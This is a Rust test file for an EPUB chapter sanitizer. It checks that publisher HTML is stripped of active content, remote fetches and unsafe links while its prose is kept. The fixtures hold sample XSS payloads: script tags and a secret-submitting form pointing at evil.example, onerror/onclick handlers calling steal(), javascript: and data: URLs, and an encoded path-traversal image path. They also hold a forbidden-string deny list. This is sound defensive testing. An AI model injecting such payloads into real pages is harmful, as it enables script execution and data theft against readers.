use comics_server::epub::sanitize::{sanitize_document, SanitizeContext};
use std::collections::HashSet;

fn resource_policy() -> (HashSet<String>, HashSet<String>) {
    let linkable = [
        "OPS/text/chapter-1.xhtml",
        "OPS/text/chapter-2.xhtml",
        "OPS/images/cover.png",
    ]
    .into_iter()
    .map(str::to_string)
    .collect();
    let raster_images = ["OPS/images/cover.png"]
        .into_iter()
        .map(str::to_string)
        .collect();
    (linkable, raster_images)
}

#[test]
fn preserves_semantic_prose_and_rewrites_only_declared_resources() {
    let (linkable_resources, raster_image_resources) = resource_policy();
    let source = r##"<!DOCTYPE html>
<html lang="fr"><head><title>Publisher title</title><style>p { color: red }</style></head>
<body class="publisher" style="display:none">
  <h1 id="chapter" onclick="steal()">A heading</h1>
  <p>Text with <em>emphasis</em>, <strong>strength</strong>, and <a href="#chapter">a local link</a>.</p>
  <ul><li>One</li><li>Two</li></ul>
  <table><caption>Values</caption><tr><th scope="col">Name</th><td colspan="2">Value</td></tr></table>
  <img src="../images/cover.png" alt="Cover" style="position:fixed" />
  <a href="chapter-2.xhtml#target">Next chapter</a>
  <a href="https://example.com/reference">External reference</a>
</body></html>"##;

    let output = sanitize_document(
        source,
        SanitizeContext {
            document_path: "OPS/text/chapter-1.xhtml",
            publication_base: "/publications/book/generation/",
            linkable_resources: &linkable_resources,
            raster_image_resources: &raster_image_resources,
            title: "Compiled chapter",
            language: "en",
        },
    );

    assert!(output.contains("<h1 id=\"pub-chapter\">A heading</h1>"));
    assert!(output.contains("<em>emphasis</em>"));
    assert!(output.contains("<strong>strength</strong>"));
    assert!(output.contains("<ul><li>One</li><li>Two</li></ul>"));
    assert!(output.contains("<table>"));
    assert!(output.contains("scope=\"col\""));
    assert!(output.contains("colspan=\"2\""));
    assert!(output.contains("src=\"/publications/book/generation/OPS/images/cover.png\""));
    assert!(output.contains("href=\"#pub-chapter\""), "{output}");
    assert!(output
        .contains("href=\"/publications/book/generation/OPS/text/chapter-2.xhtml#pub-target\""));
    assert!(output.contains("href=\"https://example.com/reference\""));
    assert!(output.contains("<html lang=\"en\">"));
    assert!(output.contains("<title>Compiled chapter</title>"));
    assert!(output
        .contains("<link rel=\"stylesheet\" href=\"/publications/book/generation/__prose.css\">"));
    assert!(!output.contains("Publisher title"));
    assert!(!output.contains("onclick"));
    assert!(!output.contains("style=\""));
    assert!(!output.contains("class=\""));
}

#[test]
fn removes_active_content_forms_styles_and_undeclared_fetches() {
    let (linkable_resources, raster_image_resources) = resource_policy();
    let source = r##"<html><head>
      <meta http-equiv="refresh" content="0;url=https://evil.example" />
      <meta http-equiv="Content-Security-Policy" content="default-src *" />
      <base href="https://evil.example/" />
      <link rel="stylesheet" href="https://evil.example/publisher.css" />
      <style>@import url(https://evil.example/style.css)</style>
    </head><body>
      <script src="https://evil.example/script.js">steal()</script>
      <form action="https://evil.example/submit"><input name="secret" /><button>Send</button></form>
      <iframe src="https://evil.example/frame"></iframe>
      <object data="https://evil.example/object"></object>
      <embed src="https://evil.example/embed" />
      <svg xmlns="http://www.w3.org/2000/svg"><script>stealSvg()</script><image href="https://evil.example/svg.png" /></svg>
      <img src="https://evil.example/remote.png" />
      <img src="../../outside.png" />
      <img src="../images/not-declared.png" />
      <img src="chapter-2.xhtml" alt="Not an image" />
      <a href="javascript:steal()">Unsafe</a>
      <a href="data:text/html,unsafe">Data</a>
      <p onmouseover="steal()" style="background:url(https://evil.example/bg)">Readable text</p>
    </body></html>"##;

    let output = sanitize_document(
        source,
        SanitizeContext {
            document_path: "OPS/text/chapter-1.xhtml",
            publication_base: "/publications/book/generation/",
            linkable_resources: &linkable_resources,
            raster_image_resources: &raster_image_resources,
            title: "Chapter",
            language: "en",
        },
    );

    for forbidden in [
        "<script",
        "<style",
        "<form",
        "<input",
        "<button",
        "<iframe",
        "<object",
        "<embed",
        "<svg",
        "content=\"0;url=",
        "default-src *",
        "publisher.css",
        "@import",
        "stealSvg",
        "evil.example",
        "outside.png",
        "not-declared.png",
        "src=\"/publications/book/generation/OPS/text/chapter-2.xhtml\"",
        "javascript:",
        "data:text",
        "onmouseover",
        "style=\"",
    ] {
        assert!(
            !output.contains(forbidden),
            "survived: {forbidden}\n{output}"
        );
    }
    assert!(output.contains("Readable text"));
    assert!(output.contains("Unsafe"));
    assert!(output.contains("Data"));
    assert!(output.contains(
        "default-src 'none'; connect-src 'none'; script-src blob:; style-src 'self' blob:; img-src 'self' blob: data:; font-src blob: data:; object-src 'none'; frame-src 'none'; form-action 'none'"
    ));
}

#[test]
fn percent_encodes_reserved_resource_path_segments_after_lookup() {
    let linkable_resources = HashSet::new();
    let raster_image_resources = ["OPS/images/cover#front?.png", "OPS/%2e%2e/admin/pixel.png"]
        .into_iter()
        .map(str::to_string)
        .collect();
    let source =
        r#"<img src="../images/cover%23front%3F.png"><img src="../%252e%252e/admin/pixel.png">"#;

    let output = sanitize_document(
        source,
        SanitizeContext {
            document_path: "OPS/text/chapter-1.xhtml",
            publication_base: "/publications/book/generation/",
            linkable_resources: &linkable_resources,
            raster_image_resources: &raster_image_resources,
            title: "Chapter",
            language: "en",
        },
    );

    assert!(
        output.contains("src=\"/publications/book/generation/OPS/images/cover%23front%3F.png\"")
    );
    assert!(output.contains("src=\"/publications/book/generation/OPS/%252e%252e/admin/pixel.png\""));
    assert!(!output.contains("/OPS/../"));
}

#[test]
fn malformed_markup_cannot_recover_executable_content() {
    let (linkable_resources, raster_image_resources) = resource_policy();
    let source =
        r##"<p>Before<script><img src=x onerror=steal()></script><svg><p onclick=steal()>After"##;

    let output = sanitize_document(
        source,
        SanitizeContext {
            document_path: "OPS/text/chapter-1.xhtml",
            publication_base: "/publications/book/generation/",
            linkable_resources: &linkable_resources,
            raster_image_resources: &raster_image_resources,
            title: "Chapter",
            language: "en",
        },
    );

    assert!(output.contains("Before"));
    assert!(!output.contains("<script"));
    assert!(!output.contains("<svg"));
    assert!(!output.contains("onerror"));
    assert!(!output.contains("onclick"));
    assert!(!output.contains("steal()"));
}
